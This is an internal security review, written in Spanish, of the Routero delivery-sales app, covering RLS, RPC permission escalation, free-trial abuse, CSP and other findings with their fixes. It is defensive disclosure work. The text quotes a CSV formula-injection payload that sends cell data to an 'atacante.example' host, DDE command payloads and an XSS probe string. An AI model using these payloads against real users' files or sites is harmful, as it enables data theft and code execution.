# Revisión de seguridad de Routero — 23 nov 2026

> Nota, 26 nov 2026: las rutas de este informe son anteriores a la reorganización del repositorio (la app está hoy en `app/`, la web de venta en `venta/`; ver `README.md`). Los archivos de migración citados se consolidaron en un solo archivo, `supabase/migrations/20261125000500_routero_esquema.sql` (las migraciones citadas son su historia; los nombres de función y tabla se encuentran buscándolos en ese archivo). El informe no se reescribió.

Alcance: lo que entró del PR #29 al #39 (accesibilidad, bases de camiones, suscripciones y panel del operador, planes de membresía, vista de facturación, eliminar cuenta, importar piloto, personalización de la ruta, inglés/i18n) y la base de seguridad del servidor (migraciones `20261116…` a `20261121000800`, función Edge `eliminar-cuenta`, cliente JS). Base: `main` en `e9149b4`. Rama de las correcciones: `seguridad-revision-1123`.

Método: se aplicaron todas las migraciones de Routero a un PostgreSQL desechable y se consultó el catálogo (RLS, políticas, grants, `search_path`); se llamaron las RPC como atacante (dueño de otra empresa, usuario sin empresa, vendedor, chofer, operador); se leyó el código de cada pantalla que arma HTML; y se corrió una sonda de navegador (Chrome) que llena de `"'><img src=x onerror=…>` todos los textos libres (clientes, productos, ventas, pagos, configuración, vendedores, zonas, categorías, vocabulario personalizado) y recorre 18 rutas. Nada se probó contra el Supabase real.

## Resumen

| #    | Gravedad                | Hallazgo                                                                                       | Estado                                                                                                                     |
| ---- | ----------------------- | ---------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------- |
| S-01 | Media                   | Inyección de fórmulas en los CSV exportados                                                    | Corregido en la rama                                                                                                       |
| S-02 | Media                   | Numeración (`contadores_iniciar`) ignora el solo lectura del plan                              | Corregido en la rama                                                                                                       |
| S-03 | Media                   | Prueba gratis renovable creando y borrando empresas                                            | Corregido en la rama `prueba-unica-csp`; el hueco de "borrar la cuenta y registrarse con el mismo correo" se cerró en S-15 |
| S-04 | Media                   | Sin Content-Security-Policy (defensa en profundidad contra XSS)                                | Corregido en la rama `prueba-unica-csp`                                                                                    |
| S-05 | Baja                    | La personalización de la ruta del chofer solo oculta en pantalla                               | Pendiente (aviso a la persona usuaria)                                                                                     |
| S-06 | Baja                    | Funciones auxiliares de `routero_private` ejecutables por `authenticated`                      | Aceptado (no se revoca: las políticas RLS dependen de ellas; el esquema no está expuesto)                                  |
| S-07 | Baja                    | `routero_guardar_marca` no valida tipos ni largos por campo                                    | Corregido (`20261123000800`)                                                                                               |
| S-08 | Baja                    | Empresas anteriores al plan quedan en "prueba" sin fecha de vencimiento                        | Pendiente (acción del operador)                                                                                            |
| S-09 | Baja                    | Funciones del plan: módulos que solo se aplican en pantalla                                    | Pendiente (documentar)                                                                                                     |
| S-10 | Baja                    | Nombres de vendedor/chofer del panel salen de metadatos que edita el propio usuario            | Pendiente (propuesta)                                                                                                      |
| S-11 | Baja                    | Token del worker de borrado se compara sin tiempo constante                                    | Corregido                                                                                                                  |
| S-12 | Media (regla del dueño) | Fotos de La Popular (300 archivos) y clientes reales de ejemplo en lo publicado                | Corregido: ya no se publican; la URL del piloto sigue sin publicarse                                                       |
| S-13 | Informativo             | `routero_politica_borrado()` ejecutable por anónimos                                           | Intencional; sin cambios                                                                                                   |
| S-14 | Media                   | `perfiles:editar` equivale a dueño (se agrega permisos a sí mismo o se asigna el perfil Dueño) | Corregido (`20261123000800`)                                                                                               |
| S-15 | Media                   | Prueba gratis renovable borrando la cuenta y registrando el mismo correo                       | Corregido (`20261123000800`); `ip_cliente()` más estricta                                                                  |
| S-16 | Baja                    | La app nativa no tiene CSP                                                                     | Corregido (`<meta>` en `app-nativa/www`)                                                                                   |
| S-17 | Baja                    | Sin tope de empresas por creador                                                               | Ya existía (5 por creador, `demasiadas empresas`); ahora con prueba SQL y sin cambio de valor                              |
| S-18 | Baja                    | La CSP permite cualquier `*.supabase.co`                                                       | Corregido (host exacto de `js/routero-config.js`)                                                                          |
| S-19 | Baja                    | Acciones de GitHub sin fijar por SHA                                                           | Corregido (`.github/workflows/pruebas.yml`)                                                                                |
| S-20 | Regla del dueño         | Documentos públicos con apellido, ciudad y código postal del operador                          | Corregido (solo "Matias Velasquez" y el correo de soporte)                                                                 |

No se encontró: tablas con `empresa_id` sin RLS en `public`, RPC `SECURITY DEFINER` sin `search_path` fijo, RPC de otra empresa que responda a un ajeno, escalada de permisos por perfil, cambio de plan/prueba por el dueño, borrar a otra persona u otra empresa, XSS por datos de usuario, ni claves secretas en el repositorio. Detalle en "Lo que se verificó y está bien".

---

## S-01 · Inyección de fórmulas en CSV — Media — CORREGIDO

- **Dónde:** `js/02-util.js` `escribirCSV` (usada por Configuración → Exportar CSV, `js/28-config.js:579`; faltantes de inventario, `js/25-inventario.js:215`; historial del piloto, `js/29-traer-piloto.js:582`).
- **Ataque:** un vendedor con `clientes:editar` crea un cliente llamado `=HYPERLINK("http://atacante.example/?x="&A1,"Ver")` (o `+cmd|' /C calc'!A0`, `-2+3+cmd|…`, `@SUM(…)`) o lo escribe en una nota o dirección. El dueño exporta clientes/ventas a CSV y lo abre en Excel o Sheets: la celda se ejecuta como fórmula (exfiltra celdas vecinas, abre enlaces, en Excel de escritorio puede lanzar DDE). Es una escalada de un rol bajo al equipo del dueño.
- **Corrección:** `celdaSegura()` antepone una comilla simple a toda celda que empiece con `= + - @`, tabulador o retorno, salvo números y teléfonos (solo dígitos, espacios, paréntesis y guiones, con `+`/`-` inicial). El envío a Google Sheets (`integraciones/sheets.js:125`) ya usa `valueInputOption=RAW`, así que no se veía afectado.
- **Prueba:** `pruebas/prueba_logica.js`, "CSV: una celda que empieza con = + - @ no se ejecuta como fórmula". Verificado que falla sin el arreglo.

## S-02 · La numeración ignora el solo lectura del plan — Media — CORREGIDO

- **Dónde:** `supabase/migrations/20261118000200_routero_catalogo_chofer.sql:372` (`contadores_iniciar`); el guardián de plan de `20261121000600_routero_suscripciones.sql` es un disparador por tabla y esta función escribe en `routero_private.contadores` y `routero_private.auditoria`, que no lo tienen.
- **Ataque:** una empresa suspendida, cancelada o vencida (por falta de pago o por abuso) conserva "solo lectura aplicado en servidor" salvo para este endpoint: el dueño llama `routero_contadores_iniciar(empresa, 500000, 500000)` y cambia la numeración de tickets y recibos. Demostrado: con la empresa en `suspendida`, `guardar_marca` falla con `P0402` y `contadores_iniciar` responde `aplicada`.
- **Corrección:** `20261123000100_routero_seguridad.sql` envuelve la función vigente (la original pasa a `contadores_iniciar_sin_plan`, sin grants): primero `exigir_permiso(config:numeracion)` (un ajeno recibe `42501` y no deja ni cupo de dispositivo), luego `comprobar_suscripcion` (`P0402`). `service_role` sigue pudiendo en cualquier empresa.
- **Prueba:** `supabase/pruebas/pruebas_seguridad.sql` (enganchada en `supabase/pruebas/sql.sh`, base `lp_pers`): falla sin la migración con "NO FALLO", pasa con ella.

## S-03 · Prueba gratis renovable — Media — CORREGIDO (rama `prueba-unica-csp`)

- **Dónde:** `supabase/migrations/20261119000100_routero_perfiles.sql:1308` (`crear_empresa`: tope de 5 empresas **vivas** por creador) + `20261121000700_routero_planes_membresia.sql:37` (cada empresa nueva trae 14 días) + `20261121000400_routero_eliminar_cuenta.sql` (el dueño puede borrar su empresa).
- **Ataque:** crear empresa → usar 14 días → "Eliminar empresa" → crear otra: pruebas indefinidas sin pasar nunca al plan de pago, y sin límite si se usan varios correos (el registro no exige más que un correo; si Supabase Auth no exige confirmación, ni siquiera correos reales).
- **Corrección (decisión de Matías: una prueba por cuenta de por vida y máximo 2 por IP cada 180 días):** `20261123000300_routero_prueba_unica.sql`. `crear_empresa` consulta `routero_private.pruebas_usadas` (solo huellas SHA-256 con sal generada en la base, sin claves foráneas: no se borra al eliminar empresa o cuenta; la huella de IP se anula a los 180 días). Sin prueba, la empresa nace `vencida` (solo lectura, `P0402`) con `prueba_negada = 'cuenta'|'ip'` y "My plan" lo explica. Sin cabecera de IP, con IP privada, inválida o sin la sal `sal_ip`, no se bloquea por IP. El operador concede o extiende con `routero_operador_cambiar` como antes. Pruebas: `supabase/pruebas/pruebas_prueba_unica.sql`, `pruebas/prueba_sin_prueba.js`. Retención declarada en `legal/privacidad.md` y `ELIMINAR_CUENTA.md`. **Seguimiento (S-15):** una persona que elimina su cuenta y se registra de nuevo con otro id ya no recibe otra prueba si usa el mismo correo (ver S-15). Sigue sin cubrirse quien usa un correo distinto (lo frena el límite por IP). Debe confirmarse en routero-pruebas qué cabecera de IP llega de verdad (`cf-connecting-ip`, `x-real-ip`, `x-forwarded-for`).
- **Propuesta original (superada):** tabla privada append-only `routero_private.pruebas_usadas(usuario_id, correo_normalizado, empresa_id, creada_en)` que `crear_empresa` consulta (p. ej. una prueba por correo confirmado cada 12 meses; empresas nuevas del mismo creador heredan la fecha de fin de la anterior); exigir correo confirmado para crear empresa; revisar en Auth: confirmación de correo obligatoria y límite de registros por IP.

## S-04 · Sin Content-Security-Policy — Media (defensa en profundidad) — CORREGIDO (rama `prueba-unica-csp`)

- **Dónde:** `netlify.toml:10-14` (solo `nosniff`, `Referrer-Policy`, `Permissions-Policy`). No hay CSP, ni `frame-ancestors`.
- **Riesgo:** el cliente escapa bien (ver abajo), pero un solo `innerHTML` futuro sin `esc()` sería XSS almacenado entre roles (vendedor → dueño → operador). Un CSP convierte ese error en inofensivo: bloquea los atributos `onerror=`/`onclick=` inyectados y los scripts ajenos.
- **Corrección:** `netlify.toml` lleva ahora una CSP estricta y las demás cabeceras (ver el comentario del archivo): `script-src 'self'` SIN 'unsafe-inline' ni hashes (el único script en línea pasó a `js/00-splash.js`; se quitó el único `onsubmit=` en línea; la hoja de impresión del recibo ya no escribe un `<script>`; `fetch(data:)` se cambió por una conversión local a Blob), `frame-ancestors 'none'`, `object-src 'none'`, `base-uri`/`form-action 'self'`, `connect-src` solo Supabase, HSTS, `nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy` mínima. **Excepción documentada:** `style-src` conserva 'unsafe-inline' (~110 atributos `style=` en plantillas, el `<style>` de la vista previa y las hojas de impresión); un estilo inyectado no ejecuta código. Pruebas: `pruebas/prueba_csp.js` (política y código), `pruebas/e2e_csp.py` (Chrome sobre dist/sitio con las cabeceras reales: arranque, service worker, registro, fotos, POS, impresión, 0 violaciones) y `herramientas/verificar-sitio-publicado.js` en CI (S-12: sin clave ni URL del piloto, sin source maps ni archivos internos). Propuesta original, conservada abajo: `Content-Security-Policy: default-src 'self'; script-src 'self' 'sha256-<hash del único <script> en línea de index.html:101>'; style-src 'self' 'unsafe-inline'; img-src 'self' data: blob: https://*.supabase.co; connect-src 'self' https://*.supabase.co wss://*.supabase.co; worker-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'`. Probarlo en una vista previa de Netlify con `Content-Security-Policy-Report-Only` primero y correr `e2e*.py` contra esa URL (no se aplicó aquí porque `pruebas/e2e_iframe.py` y el empaquetado nativo dependen de cómo se enmarca la app y no se pudo validar sin publicar). Para enmarcado: decidir `frame-ancestors 'self'` o la lista de orígenes permitidos.

## S-05 · La vista del chofer es solo pantalla — Baja — PENDIENTE

- **Dónde:** `js/26-entregas.js:74` (`campoRuta`) y `supabase/migrations/20261121000100_routero_personalizacion_ruta.sql`.
- **Qué pasa:** el dueño puede apagar teléfono, saldo, productos o notas para el chofer. Es presentación: las políticas `clientes`/`ventas`/`pagos` (`chofer_ve_cliente`, `chofer_ve_venta`, `alcanza_venta`) entregan la ficha completa de los clientes de sus paradas por la API. Un chofer con las herramientas del navegador ve el saldo y el teléfono "ocultos".
- **Propuesta:** decirlo en el texto de la opción ("solo cambia lo que se muestra"); si debe ser control de acceso, hacerlo en `cambios_desde` y en las políticas (quitar claves de `datos`) según `vistas.ruta.campos`.

## S-06 · Auxiliares de `routero_private` ejecutables por `authenticated` — Baja — PENDIENTE / no verificable

- **Dónde:** p. ej. `es_chofer(empresa, usuario)` (`20261119000100_routero_perfiles.sql:284`), `zona_empresa(empresa)` (`:218`), `hoy_empresa`, `permisos_de`. Son `SECURITY DEFINER` y necesitan `EXECUTE` para las políticas RLS.
- **Riesgo:** si el esquema `routero_private` estuviera en "Exposed schemas" del panel de Supabase, cualquiera con sesión podría preguntar si un `usuario` es chofer activo de una `empresa` ajena o leer la zona horaria de otra empresa. Con solo `public` expuesto (configuración por defecto) no es alcanzable.
- **Qué hacer:** confirmar en Supabase → Settings → API que "Exposed schemas" sea solo `public` (no se puede ver desde el repositorio: `supabase/config.toml` no lo fija). Opcional: añadir `if not routero_private.es_miembro(p_empresa) then return null/false` a esas funciones.

## S-07 · `routero_guardar_marca` valida poco — Baja — CORREGIDO

- **Dónde:** `supabase/migrations/20261119000100_routero_perfiles.sql:1418`: solo comprobaba las claves y 300 000 caracteres en total.
- **Ataque (limitado):** quien tuviera `config:empresa` podía guardar `nombre` de 250 000 caracteres, HTML (`<img onerror…>`), objetos anidados, `logo: "javascript:…"` o un `colorPrincipal` arbitrario, que viajan a todos los dispositivos de la empresa. El cliente lo neutraliza (`hexValido`, logo solo `data:image/png|jpeg`, todo con `esc()`), por eso era baja.
- **Corrección:** `20261123000800_routero_seguridad_2.sql` reemplaza la función (`create or replace`, mismos permisos): cada valor es texto (o `null`; `logoEnRecibo` booleano); `nombre` ≤ 120, `nombreCorto`/`telefono` ≤ 40, `ciudad`/`estado` ≤ 100, `eslogan`/`email`/`sitioWeb` ≤ 200; los textos rechazan `<`, `>` y caracteres de control; los colores son `#RRGGBB` (o vacíos); `logo` es vacío, `data:image/(png|jpeg|webp);base64,…` de hasta 280 000 letras (el cliente reduce a 200 KB = 273 000 letras en base64; el tope total de la marca sigue siendo 300 000) o una URL `https://` de hasta 500 caracteres sin comillas, espacios ni `<>`. Error `22023`.
- **Prueba:** `supabase/pruebas/pruebas_seguridad_2.sql` (decenas de marcas inválidas rechazadas, las válidas aceptadas, un vendedor recibe `42501`).

## S-08 · Empresas previas al plan sin fecha de prueba — Baja — PENDIENTE (operador)

- **Dónde:** `20261121000600_routero_suscripciones.sql:74` (alta de `suscripciones` para empresas existentes, `fin_prueba` nulo) y `20261121000700…:37` (el valor por omisión de 14 días solo rige para empresas nuevas).
- **Efecto:** una empresa creada antes del 21 nov queda en estado `prueba` con `fin_prueba` nulo y nunca vence. Está dicho en la migración; conviene fijarles fecha desde el panel del operador (`routero_operador_cambiar`).

## S-09 · Módulos del plan que solo existen en pantalla — Baja — PENDIENTE (documentar)

- **Dónde:** `routero_private.guardar_limites_plan` y `exigir_permiso` (`20261121000600…`) aplican en servidor `entregas`, `cobros`, `camiones`, `fotos`, `reportes`, `inventario` y `sheets`. `impuestos`, `pedidoMinimo`, `preciosCliente`, `cotizaciones`, `impresion`, `zonas`, `importar` y `bloquearSinExistencias` no tienen contraparte en el servidor (son comportamiento del cliente).
- **Efecto:** el plan Esencial no ofrece `zonas`; quien manipule el cliente puede usar la función igual. Hoy no cuesta nada al negocio, pero no debe venderse como límite duro. Si alguna se vuelve de pago, hay que enforzarla en servidor.

## S-10 · Nombres del panel editables por el propio usuario — Baja — PENDIENTE

- **Dónde:** `supabase/migrations/20261121000200_routero_panel.sql:54,76`: `nombre` sale de `auth.users.raw_user_meta_data->>'nombre'`, que cada persona puede cambiar con `auth.updateUser`, sin largo máximo.
- **Efecto:** un vendedor puede llamarse como otro (o con 100 000 caracteres) y confundir el panel del dueño; las cifras siguen agrupadas por UUID. **Propuesta:** `left(nombre, 80)` y mostrar también el correo o el prefijo del UUID.

## S-11 · Comparación del token del worker — Baja — CORREGIDO

- **Dónde:** `supabase/functions/_shared/borrado.mjs` (`!==` sobre `x-routero-worker`).
- **Corrección:** `tokenIgual()` compara las huellas SHA-256 de ambos valores (siempre 32 bytes: no se filtra el largo del secreto) con un OR acumulado sin salidas tempranas (Web Crypto, igual en Deno y Node). Rechaza vacíos, prefijos, otro largo y otra capitalización. No se agregó límite de intentos (lo ofrece la plataforma de Edge Functions).
- **Prueba:** `pruebas/prueba_eliminar_cuenta.js` ("Endpoint: …").

## S-12 · Datos de La Popular en lo publicado — Media (regla del dueño) — CORREGIDO

Regla del dueño: los datos de La Popular son confidenciales y no deben aparecer en Routero.

- **Qué había:** `node herramientas/build-pages.js app` publicaba 300 fotos de producto con nombre legible (`dist/sitio/datos-empresas/la-popular/fotos/V-agua-deer-park-…webp`, el surtido de La Popular, tomadas de catálogos de proveedores), y `js/i18n/{es,en}.js` usaban clientes reales como texto de ejemplo ("Pizzaria Sol Naciente", "Pizzaria Oeste").
- **Corrección:**
  - `build.js` no copia `datos-empresas/` cuando corre con `ROUTERO_PUBLICO=1`. Esa variable la pone `herramientas/build-pages.js app` (Cloudflare Pages) y `app-nativa/scripts/preparar-web.js` (app de las tiendas; además nunca copia esa carpeta a `www/`). `node build.js` a secas (modo local, pruebas, `dist/index.html`) conserva las fotos: viven en el repositorio privado y las usan `pruebas/e2e_fotos.py`, `prueba_fotos.js` y `herramientas/generar-semilla.js`. El semilla pública ya era neutra, así que ningún dato publicado referencia esas fotos; la importación del piloto (`js/29-traer-piloto.js`) lee el IndexedDB del dispositivo, no estos archivos.
  - `herramientas/verificar-sitio-publicado.js` falla si en lo publicado hay cualquier ruta bajo `datos-empresas/` o con `la-popular`, o si un texto lleva `datos-empresas/la-popular`, "Distribuidora La Popular", proveedores o clientes de La Popular. Queda en el build de Pages (el build falla y no publica) y en `pruebas/prueba_csp.js` (cada caso se prueba con un sitio armado a propósito). Los comentarios de código que dicen "La Popular" y el prefijo técnico `lapopular:` del almacén local no son datos y no se buscan.
  - Los ejemplos de `js/i18n` ahora son inventados ("Pizzería de ejemplo", "Café La Esquina"; "Sample Pizzeria", "Corner Cafe").
- **Sigue igual (sin cambio de decisión):** `js/supabase-config.js` lleva la URL y la clave _publishable_ del piloto en el repositorio y en `dist/index.html` (archivo único); el sitio de Pages y la app nativa las reemplazan por `LP_SUPABASE = null` (verificado). No hay claves secretas en el árbol. No se pudo comprobar que `VBonsai7/routero` sea privado: los datos de La Popular viven en él (`js/00-datos-semilla.js`, `datos/`, `datos-empresas/`), así que debe serlo.
- **Pendiente (decisión del dueño):** `js/00-datos-semilla.js` y `datos-empresas/` siguen en el repositorio por las pruebas locales; si el repositorio llegara a ser público habría que sacarlos del historial.

## S-13 · `routero_politica_borrado()` para anónimos — Informativo

`20261121000400_routero_eliminar_cuenta.sql:251` la concede a `anon` a propósito (la página pública `legal/eliminar-cuenta.html` muestra los días de conservación). Solo devuelve días y fundamento. Es la única función ejecutable por `anon`.

---

## Segunda revisión (misma fecha, auditoría independiente) · S-14 a S-20

Rama `seguridad-1123b`. Migración nueva y solo aditiva: `supabase/migrations/20261123000800_routero_seguridad_2.sql`; pruebas SQL en `supabase/pruebas/pruebas_seguridad_2.sql` (enganchadas en `supabase/pruebas/sql.sh`, base `lp_pers`).

### S-14 · `perfiles:editar` equivale a "dueño" — Media — CORREGIDO

- **Dónde:** `routero_private.exigir_no_escalar` (`20261119000100…:1318`) salía temprano para quien tuviera `perfiles:editar`.
- **Ataque:** una persona con `perfiles:editar` + `equipo:gestionar` (p. ej. un "Gestor") se asignaba el perfil Dueño o, con `routero_perfil_guardar`, se agregaba cualquier permiso al perfil que ya tenía.
- **Corrección:** solo el dueño (el creador de la empresa o quien tiene el perfil de plantilla `dueno`: `routero_private.es_dueno`) puede dar permisos que no tiene. Todos los demás solo asignan/invitan con perfiles cuyos permisos son un subconjunto de los suyos (`exigir_no_escalar`), y `perfil_guardar`/`perfil_eliminar` (envueltas: las originales pasan a `…_sin_tope`, sin grants) exigen que el perfil resultante Y el perfil que se edita o elimina quepan en sus permisos; así tampoco pueden agregarse permisos a su propio perfil ni editar el del dueño. Las reglas de "siempre queda un gestor" y "el creador conserva la gestión" siguen como estaban.
- **Cliente:** nota bajo el permiso `perfiles:editar` (`perm.nota`, es/en) en el editor de perfiles; `pruebas/e2e_perfiles.py` la comprueba.
- **Límite conocido:** quien tiene `equipo:gestionar` todavía puede cambiar de perfil (hacia uno menor) o dar de baja a una persona con más permisos que él; no escala privilegios propios y las reglas de último gestor/creador lo acotan. No se cambió.

### S-15 · La prueba gratis se renueva borrando la cuenta y registrando el mismo correo — Media — CORREGIDO

- **Dónde:** `20261123000300_routero_prueba_unica.sql` guardaba solo la huella de `auth.uid()`.
- **Corrección:** `pruebas_usadas.correo_huella` = SHA-256 con la misma sal secreta del libro (`sal_usuarios`, prefijo `c`) del correo normalizado (minúsculas, sin espacios; en `gmail.com`/`googlemail.com` sin puntos ni `+etiqueta`, y `googlemail` = `gmail`). `consumir_prueba` rechaza (`prueba_negada = 'cuenta'`) si la huella del usuario O la del correo ya se usó; ambas viven en la misma tabla sin claves foráneas que nunca se borra (el flujo de eliminar empresa/cuenta no la toca; la prueba lo verifica con el flujo real de borrado). Las filas ya existentes se completan con la huella del correo de quienes todavía existen. `legal/privacidad.md` (secciones 3 y 7) y `ELIMINAR_CUENTA.md` ahora hablan de tres huellas.
- **`ip_cliente()`:** si `cf-connecting-ip` está presente (Cloudflare la sobrescribe), decide SOLA: si no es válida o es privada no hay control por IP y no se cae a `x-real-ip`/`x-forwarded-for`, que el cliente puede escribir. Sin ella: `x-real-ip` y el PRIMER valor de `x-forwarded-for`, con el supuesto (comentado en la migración) de que un proxy de confianza las escribe.
- **No cubierto:** quien se registra con otro correo distinto sigue recibiendo otra prueba (solo lo frena el límite de 2 por IP); no se puede evitar sin verificación de identidad.

### Revisión independiente de `seguridad-1123b` (migración `20261123000900_routero_seguridad_3.sql`)

- **S-14 (cierre del bypass):** `exigir_no_escalar` y los envoltorios de `perfil_guardar`/`perfil_eliminar` rechazan (`42501`) todo perfil de plantilla `dueno` si quien actúa no es el dueño (`es_dueno_de`), aunque el perfil de esa persona cubra todos los permisos del Dueño. Así `es_dueno` no se alcanza por un perfil que dio un no dueño. Quien ya recibió ese perfil antes de la corrección sigue siendo dueño a efectos de estas reglas: revisar a mano los miembros con el perfil Dueño.
- **S-14 (invitaciones):** `invitaciones.invitado_por`; `aceptar_invitacion` comprueba de nuevo que quien invitó siga siendo miembro activo con `equipo:gestionar` y que el perfil invitado quepa en sus permisos actuales (o que sea el dueño); si no, `42501`. Las invitaciones anteriores (sin autor) nunca valen para el perfil Dueño.
- **S-15:** la +etiqueta se quita en todos los dominios (los puntos, solo en Gmail) y se recalculan las huellas existentes cuyo correo se conoce. `ip_cliente()`: sin `cf-connecting-ip` usa el ÚLTIMO valor de `x-forwarded-for` (el que agrega el proxy de confianza), luego `x-real-ip`, y si no hay nada utilizable el cubo `desconocida`, que se limita como cualquier IP (falla cerrado); sin `request.headers` (SQL administrativo) sigue sin control. Con una IP pública se usa la última entrada pública del encabezado.
- **S-07:** `sitioWeb` solo vacío o `http(s)://`, `email` con forma de correo, `telefono` solo dígitos, espacio y `+ ( ) -`. Los recibos y las hojas impresas escapan estos campos (`esc()` en `js/recibo.js`, `js/12-impresion.js`); `sitioWeb` no se imprime.

### S-16 · App nativa sin Content-Security-Policy — Baja — CORREGIDO

- `app-nativa/scripts/preparar-web.js` pone la misma política de la web (`herramientas/cabeceras.js`, `cspMeta()`) como `<meta http-equiv="Content-Security-Policy">` justo tras `<meta charset>` en cada `.html` de `www/` (menos `frame-ancestors`, que un `<meta>` no puede fijar). `app-nativa/scripts/verificar.js --www` la exige y `pruebas/prueba_nativo.js` la prueba. No se pudo correr una app nativa real en esta sesión: la CSP está probada como política (misma que e2e_csp.py recorre en Chrome), no en el WebView de Capacitor.

### S-17 · Tope de empresas por creador — Baja — YA EXISTÍA

- `crear_empresa` rechaza la 6.ª empresa de un creador (`demasiadas empresas`, `22023`; el cliente lo traduce con `login.9`). El hallazgo decía que no había tope: el tope es 5, más estricto que los 10 propuestos, así que no se cambió. Ahora tiene prueba SQL (`pruebas_seguridad_2.sql`).

### S-18 · CSP con `*.supabase.co` — Baja — CORREGIDO

- `herramientas/cabeceras.js` toma el host exacto de `js/routero-config.js` y lo pone en `connect-src` (https y wss) e `img-src`; sin comodín. `verificar-sitio-publicado.js` exige que el host de la CSP sea el de la configuración publicada y rechaza el comodín u otro proyecto. Cambiar de proyecto de Supabase exige cambiar `js/routero-config.js` y volver a armar. `style-src 'unsafe-inline'` se mantiene (excepción documentada en S-04).

### S-19 · Acciones de GitHub sin fijar — Baja — CORREGIDO

- `.github/workflows/pruebas.yml`: `actions/checkout`, `setup-node`, `setup-python` y `upload-artifact` fijadas por SHA de commit con la versión en un comentario (SHA leídos con `git ls-remote` de los repositorios oficiales; la API de GitHub no estaba disponible en la sesión). Dependabot/Renovate pueden actualizarlas.

### S-20 · Datos del operador en páginas públicas — Regla del dueño — CORREGIDO

- Las páginas públicas nombran al operador solo como "Matias Velasquez" y dan `routero.support@gmail.com` como contacto: se quitó el apellido, la ciudad y el código postal de `legal/config.json` (la clave `direccionComercial` se eliminó), de `legal/*.md` (la dirección postal desapareció; la jurisdicción pasa de "condado de Camden" a "Nueva Jersey"), de los documentos generados (`legal/*.html`, `js/09-legal-documentos.js`, `manifest.json`), de `sitio-venta/i18n` y de `app-nativa/FICHA_TIENDAS.md`. La versión de los documentos pasó a `2026-11-23-borrador-3` (el texto cambió). Revisar con asesoría legal: los términos ya no dan dirección postal ni condado.

### Aceptado, sin cambio

- **S-06:** no se revoca `EXECUTE` a `authenticated` en las funciones auxiliares de `routero_private`: las políticas RLS las evalúan con los privilegios de quien consulta y dejarían de funcionar. El esquema no está expuesto (confirmar "Exposed schemas" = `public` en el panel de Supabase).

---

## Lo que se verificó y está bien

1. **RLS.** Todas las tablas de `public` (`bases`, `camiones`, `clientes`, `config`, `empresas`, `legal_*`, `lineas_venta`, `membresias`, `movimientos`, `pagos`, `paradas`, `perfiles`, `productos`, `routero_senal`, `rutas`, `variantes`, `ventas`) tienen RLS y una política de lectura filtrada por permiso/empresa; `authenticated` solo tiene `SELECT` (toda escritura va por RPC). Las tablas de `routero_private` no tienen RLS pero tampoco ningún grant para `anon`/`authenticated` (comprobado con `information_schema.role_table_grants`); las nuevas de suscripciones sí tienen RLS activado además. Claves foráneas compuestas `(empresa_id, id)` en todas las relaciones entre tablas del negocio: no se puede apuntar a una fila de otra empresa.
2. **`SECURITY DEFINER`.** 0 funciones sin `search_path` fijo en `public` y `routero_private`. `anon` solo ejecuta `routero_politica_borrado`. Las funciones del worker de borrado (`routero_borrado_*`) son solo `service_role`.
3. **Aislamiento entre empresas.** Sonda automática (ahora prueba permanente en `pruebas_seguridad.sql`): cada `public.routero_*(p_empresa, …)` llamada como dueño de otra empresa y como usuario sin empresa no responde nada (solo `routero_personalizacion` devuelve `null`).
4. **Permisos por perfil.** Las RPC usan `exigir_permiso`/`exigir_alguno`/`puede` (no el nombre del rol). Precio especial exige `catalogo:editar`; cambiar precio o descuento exige `venta:cambiar_precio`; el costo solo viaja con `costos:ver`; `exigir_no_escalar` impide asignar perfiles con más permisos de los propios.
5. **Suscripciones.** `routero_private.operadores`, `suscripciones`, `planes`, historial, pagos y dispositivos sin grants ni políticas para `authenticated`; todas las `routero_operador_*` exigen `es_operador()`; el dueño solo ve `routero_mi_plan` y el catálogo; estados vencida/suspendida/cancelada = `P0402` por disparador en todas las tablas de negocio, Storage incluido (`routero_fotos_plan`); límites de usuarios, dispositivos y módulos aplicados en servidor.
6. **Eliminar cuenta/empresa.** Solo opera sobre `auth.uid()`; la empresa solo la borra su creador con `equipo:gestionar`; la cuenta no borra empresas que tengan otras personas, exige que quede otra persona con `equipo:gestionar` y `perfiles:editar` (o traspasa la propiedad) y no deja empresas huérfanas; la función Edge verifica el JWT con `getUser`, y `procesar` exige un secreto aparte.
7. **Storage.** Ruta de foto validada por expresión regular con empresa/entidad/id; lectura solo para miembros activos; escritura con `catalogo:editar` y plan; sin borrar ni sobrescribir; `anon` sin acceso.
8. **Cliente.** Sonda de navegador con cargas XSS en todos los campos libres y en el vocabulario personalizado (con comillas): 0 ejecuciones en 18 rutas (inicio, POS, ventas, clientes, catálogo, inventario, entregas, pagos, configuración, lista, panel, plan, cuenta, importadores, detalle de venta, de cliente y recibo). Revisión de las pantallas que reciben datos del servidor (equipo, perfiles, operador, facturación, bases, panel, marca, login/invitación): todo pasa por `esc()` o `textContent`; `LP.t` con parámetros nunca se inserta como HTML sin escapar; el recibo (`recibo.js`) escapa cada renglón; los enlaces `tel:`/WhatsApp/mapa se arman con dígitos y `encodeURIComponent`; la marca valida color y logo.

## Lo que no se pudo verificar

- Ajustes de Supabase Auth (confirmación de correo, longitud de contraseña, protección contra contraseñas filtradas, límites de registro y de intentos), "Exposed schemas" y la política de red: no están en el repositorio.
- Visibilidad del repositorio en GitHub.
- Comportamiento en el Supabase real (todo se probó en PostgreSQL 16 desechable con el `auth` simulado de `supabase/pruebas/boot.sql`; los claims JWT, p. ej. `session_id`, son los que se simulan).
- La función Edge se revisó por lectura; no se desplegó ni se ejecutó con Deno.
- `app-nativa/` y `codemagic.yaml` no se tocaron ni se auditaron más allá de leer cómo arman el sitio.
